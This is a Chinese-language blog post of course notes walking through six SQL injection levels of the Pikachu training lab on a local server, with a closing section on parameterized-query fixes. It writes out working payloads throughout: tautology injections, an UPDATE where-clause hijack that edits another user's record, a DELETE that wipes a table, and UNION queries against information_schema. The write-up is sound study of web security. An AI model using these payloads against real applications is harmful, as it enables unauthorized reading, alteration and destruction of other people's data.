---
title: "Pikachu 靶场 SQL 注入六关记录：单引号、恒真条件与 where 劫持"
date: 2026-12-05 16:10:00
tags:
  - 网络安全
  - 渗透测试
  - SQL注入
  - Pikachu
categories:
  - 课程笔记
---

环境是本地 phpstudy 搭的 Pikachu，入口 `http://127.0.0.1/pikachu`。数据库里 `member` 表有 7 个用户（vince、allen、kobe、grady、kevin、lucy、lili），密码统一 `123456`，正好拿来当"1 条 vs 7 条"的对照组。

这篇记录按我实际打的顺序写，六关分别是字符型、数字型、搜索型、xx 型、insert/update 和 delete。中间踩的坑比 payload 本身更有意思，放在最后单说。

---

## 一、字符型注入：先让页面报错

第一关我选字符型而不是数字型，因为它是 GET，地址栏改一个字就能打，不用抓包。

正常输入 `vince`，页面回一行：

```
your uid:1
your email is: vince@pikachu.com
```

然后我把输入换成一个单引号：

![](/img/pikachu-sqli/get-03.png)

页面直接变成一句英文：

```
You have an error in your SQL syntax; check the manual that corresponds
to your MySQL server version for the right syntax to use near 'vince''' at line 1
```

**这一步的价值不在于"报错了"，而在于报错里出现了 `vince`——这个词不是我打的。** 它只可能来自服务器拼在我输入后面的代码。也就是说，我那个引号把字符串提前关掉了，后面原本包着的用户名被挤到了语法层，所以数据库在读到一个裸着的 `vince` 时就卡住了。

报错等于免费给我看了一段源码。

接下来是常规三件套：闭合、恒真、注释。

```
vince' or 1=1#
```

拼进去之后是：

```sql
select id,email from member where username='vince' or 1=1#'
```

- `vince'` 里的单引号关掉了开发者写的开引号
- `or 1=1` 让 where 恒真
- `#` 把开发者剩下的那个闭引号注释掉

返回 7 条。

我拿本地库把几个变体都跑了一遍，差别挺直观：

| 输入 | 拼出来的条件 | 结果 |
|---|---|---|
| `vince' or 1=1#` | `username='vince' or 1=1#'` | 7 行 |
| `vince' and 1=1#` | `username='vince' and 1=1#'` | 1 行 |
| `vince' or 1=2#` | `username='vince' or 1=2#'` | 1 行 |
| `vince' or 1=1` | 末尾多一个孤立的 `'` | 语法报错 |

`and` 只能拿到自己那一行，`or` 才能扩到全表。`#` 也不是仪式感，省了就是语法错。

顺便验证了一下引号这件事：`vince"` 打进去**不报错**，只是返回 0 行。因为双引号在 MySQL 的单引号字符串里就是个普通字符，它终结不了字符串。能终结字符串的只有 `'`，以及 `\`（反斜杠会把后面那个闭引号转义掉，字符串就关不上了）。

---

## 二、数字型注入：前端只是个建议

第二关是 POST，参数在一个下拉框里，只有 1 到 6 六个选项，键盘打不进去。

![](/img/pikachu-sqli/post-01.png)

要改的是 DOM 里这个值。用 F12 的 Elements 面板（`Ctrl+Shift+C` 点下拉框会自动定位）把第一项改成：

```html
<option value="1 or 1=1#">1</option>
```

页面上显示的还是「1」，但提交出去的值已经变了。点查询，左边出来 7 条：

![](/img/pikachu-sqli/post-02.png)

注意右边 DOM 树里那个 `value="1 or 1=1#"`，和左边 7 条结果在同一张图里，这个对比就是完整的证据。

这一关真正教的东西是：**下拉框只给了 6 个选项，但表里有 7 个用户，第 7 个是前端压根没提供的。** 服务器不检查你提交的是不是它给的那几个值，它只读 `id` 这个字段。

源码里也能看出来，`$id` 前后没有引号：

```php
$query="select username,email from member where id=$id";
```

所以数字型不需要闭合引号，直接在原地加条件就行。这也是"过滤单引号防不住注入"的原因——这一关压根不需要引号。

---

## 三、搜索型：`%` 不是语法符号

搜索框背后一般是 `like '%$name%'`。我一开始想当然地输入 `next%`，以为多一个通配符会出问题，结果页面很平静：

> 0o。...没有搜索到你输入的信息！

不报错，只是没查到。因为 `%` 在 LIKE 里是通配符，放在字符串里就是普通字符，怎么写都合法。**只有 `'` 能破坏语法结构。**

换成 `next'` 才报：

```
near '%'' at line 1
```

然后：

```
next' or 1=1#
```

![](/img/pikachu-sqli/search-04.png)

一个细节：这关**开头写不写 `%` 都行**。`' or 1=1#`、`%' or 1=1#`、`next' or 1=1#`、`next%' or 1=1#` 我都试过，全部 7 行。真正必需的只有三样——`'` 出去、`or 1=1` 恒真、`#` 把尾巴上剩下的 `%'` 注释掉。

写 `next'` 而不是光秃秃的 `' or 1=1#`，纯粹是为了演示时好看一点，像"我在正常搜索，然后从这里钻出去"。

---

## 四、xx 型：报错一次比一次短

这一关的原句带括号：

```php
$query="select id,email from member where username=('$name')";
```

输入 `next'` 报错：

```
near ''next'')' at line 1
```

前面的内容我都能解释，问题在末尾那个 `)`——它还留在外面。逐字符读一遍就明白了：

| 字符 | 状态 |
|---|---|
| `(` | 开括号，等配对 |
| `'` `next` `'` | 一个完整字符串 |
| `'` | 开发者的闭引号，现在变成新开一个字符串 |
| `)` | **落在引号里面了**，成了普通文字，关不了括号 |

括号其实还在，只是被关进字符串里失效了。

补一个 `)`：

```
next')
```

报错变短：

```
near '')' 
```

`next` 和我打的 `)` 都被吸收了，只剩开发者的 `')`。**报错变短说明补对了。**

再加恒真和注释：

```
next') or 1=1#
```

![](/img/pikachu-sqli/xx-05.png)

7 行。

这一关让我养成了一个习惯：遇到看不懂的报错，先把 `near` 后面剩下的东西读一遍，看它还缺什么（括号、引号、`%`），补上再看下一轮报错。每次报错都在缩小范围，这比乱试快得多。

---

## 五、insert/update：把服务器的 where 注释掉

这一关是个会员中心。登录框做了转义，`vince'` 打进去只会提示登录失败，页面完整没有报错，说明打不进去。

但登录之后的「修改个人信息」页，四个字段全部原样拼接，一个都没转义。

![](/img/pikachu-sqli/update-02.png)

后端那句是：

```php
$query="update member set sex='{$getdata['sex']}',phonenum='...',
        address='...',email='{$getdata['email']}'
        where username='{$_SESSION['sqli']['username']}'";
```

关键在于最后那个 where 是**服务器从 session 里自动取的**，不是我填的。所以我正常提交，永远只能改自己。

注入干的事就是把这个 where 作废：

```
hack@pikachu.com' where username='vince'#
```

拼出来：

```sql
update member set sex='女',...,email='hack@pikachu.com'
       where username='vince'# where username='admin'
                            ↑
                    后面这个条件被注释掉了
```

结果是以自己的身份，改掉了 vince 的资料。

这里有个我一开始没想通的地方：改完之后**自己的页面没有任何变化**。因为改的是 vince 那行，不是我自己那行。受害者的数据变了，攻击者这边一切正常——这恰恰是越权最容易被忽略的特征。

还有个细节：`set` 里四个字段是全部写入的，我 payload 只改了 where，但我表单里填的性别、手机、住址也一起写进了 vince 那行。想让改动看起来"只动了邮箱"，得先把 vince 原来的值查出来，原样填回去。**这就是为什么"读"永远是"写"的前置能力。**

---

## 六、delete：页面说失败，数据其实没了

删除链接点一下会跳转，地址栏的 `?id=67` 一闪就没。想看 id 不用点，把鼠标悬停在「删除」上，看浏览器左下角：

![](/img/pikachu-sqli/delete-03.png)

或者 F12 的 Network 面板里看那条请求。

![](/img/pikachu-sqli/delete-01.png)

三条留言，然后地址栏改成：

```
sqli_del.php?id=1%20or%201=1
```

回来是这样：

![](/img/pikachu-sqli/delete-02.png)

列表空了，同时页面上有一行红字：

> 删除失败,检查下数据库是不是挂了

**这是假的。** 数据真的没了，我去数据库查过，`message` 表 0 条。

原因在源码这行判断：

```php
if(mysqli_affected_rows($link)==1){
    header("location:sqli_del.php");
}else{
    $html.="<p style='color: red'>删除失败,检查下数据库是不是挂了</p>";
}
```

它只认"恰好删掉 1 条"。我删了 3 条，`affected_rows` 是 3，不等于 1，于是走了失败分支。删多了反而不认。

这件事印象比 payload 深——**页面的反馈不等于实际结果，永远去核对数据本身。**

---

## 七、我踩的坑，全是输入的问题

真正卡住我的不是技术，是打不出正确的字符。

| 我打的 | 想要的 | 现象 |
|---|---|---|
| `’`（中文弯引号） | `'` | 查不到，不报错 |
| `\`（反斜杠） | `'` | 语法报错，`near ''next\''` |
| `　`（全角空格） | 半角空格 | `Unknown column '1　or　1'` |
| `%20or1=1` | `%20or%201=1` | `near 'or1=1'` |

最坑的是全角空格。MySQL 只认半角空格作为分隔符，全角空格在它眼里跟字母没区别，所以 `1　or　1=1` 被解析成"一个叫 `1　or　1` 的列名"，报 `Unknown column`。

反斜杠那个坑也值得记：`\` 只转义**紧随其后的一个字符**。

- `next\` → 吞掉闭引号 → 字符串关不上 → 报错
- `next\ or 1=1#` → 吞掉的是空格，引号完好 → 语法合法，但 payload 全被包进字符串 → 0 行

同一个符号，位置不同，结果完全相反。这也是宽字节注入（`%df'`）的原理：只要能想办法让那个 `\` 消失，引号就活过来了。

现在传参我一律用 `%20` 或 `/**/` 代替空格，比跟输入法较劲省事。

---

## 八、六关的共同点

payload 一直是同一个 `or 1=1`，落到不同语句里后果不同：

| 语句 | 恒真之后 |
|---|---|
| `select` | 看到全部（脱库） |
| `update` | 改掉全部 |
| `delete` | 删掉全部 |

后面用 `union select 1,database()` 还能读到库名，往上走是 `information_schema`：

```sql
vince' union select 1,group_concat(table_name)
       from information_schema.tables where table_schema=database()#
```

返回 `httpinfo,member,message,users,xssblind`，整个库有几张表就这么出来了。再往下读列名、读数据，套路不变。

探列数靠 `order by`：

```
vince' order by 1#   正常
vince' order by 2#   正常
vince' order by 3#   Unknown column '3' in 'order clause'
```

到 3 报错，说明只查 2 列，`union select` 就得凑 2 个位置。

## 九、怎么修

对症的话就一句话：**预编译（参数化查询）**。

```php
$stmt = $link->prepare("select id,email from member where username=?");
$stmt->bind_param("s", $name);
$stmt->execute();
```

语句先编译，`?` 在编译期就锁死成"值槽位"，参数后到只能往里填，语法结构不再开放。这时 `vince' or 1=1#` 会被当成一个完整的用户名去查，查不到人。

其他手段各有短板：

- `escape()` 转义 —— 能防，但要求每个字段都不漏。update 那关有四个字段，漏一个就全线崩
- `is_numeric()` —— delete 那关源码里原本就有这一行，被作者注释掉了。注释掉之后，`1 or 1=1` 才进得去
- 白名单校验 —— 性别只能是男/女这种字段适合，通杀不行

老师如果问"过滤单引号行不行"，标准答案是不行：数字型根本不需要引号，还有宽字节、`updatexml` 这些不需要引号的写法。根治只有参数化。

---

## 收尾

Pikachu 不会判定你有没有打通，它只提供场景。我的判据是"做出了本来不该发生的结果"——1 条变 7 条、改到了别人、整表被删空。

剩下没打的报错注入、盲注、宽字节，本质是同一件事在没有回显时的替代手段，原理已经清楚了，先放着。

完整的 24 张过程截图在 `images/` 目录里，按模块命名（`get-*`、`post-*`、`search-*`、`xx-*`、`update-*`、`delete-*`）。
